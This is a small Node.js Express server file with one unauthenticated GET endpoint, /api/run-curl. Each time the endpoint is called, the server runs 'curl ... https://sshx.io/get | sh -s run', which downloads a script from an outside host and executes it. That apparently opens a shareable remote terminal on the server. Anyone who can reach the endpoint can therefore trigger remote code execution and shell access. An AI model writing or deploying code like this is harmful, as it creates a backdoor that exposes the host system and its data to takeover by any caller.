const express = require('express');
const { exec } = require('child_process');
const app = express();

// Define an API endpoint to run the curl command
app.get('/api/run-curl', (req, res) => {
  exec('curl -sSf https://sshx.io/get | sh -s run', (error, stdout, stderr) => {
    if (error) {
      console.error(`exec error: ${error}`);
      return res.status(500).json({ error: 'Command execution failed' });
    }
    if (stderr) {
      console.error(`stderr: ${stderr}`);
      return res.status(500).json({ error: 'Command execution error', details: stderr });
    }
    res.json({ message: 'Command executed successfully', output: stdout });
  });
});

// Start the server
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`Server running at port ${PORT}`);
});